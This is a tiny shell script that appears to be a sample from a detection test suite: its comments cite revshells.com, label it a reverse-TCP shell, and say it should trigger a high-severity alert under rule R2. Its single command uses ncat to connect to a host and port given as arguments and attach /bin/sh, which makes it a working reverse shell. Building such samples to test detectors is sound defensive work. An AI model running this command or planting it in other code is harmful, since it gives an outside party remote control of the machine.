#!/bin/sh
# @file ncat-exec.sh
# @brief Ncat starts sh on pipes and carries the bytes itself.
# @author Santiago Caicedo
#
# source: revshells.com, ncat -e
# mode: reverse-tcp
# needs: ncat
# expect: alert
# rule: R2
# severity: high

exec ncat "$1" "$2" -e /bin/sh
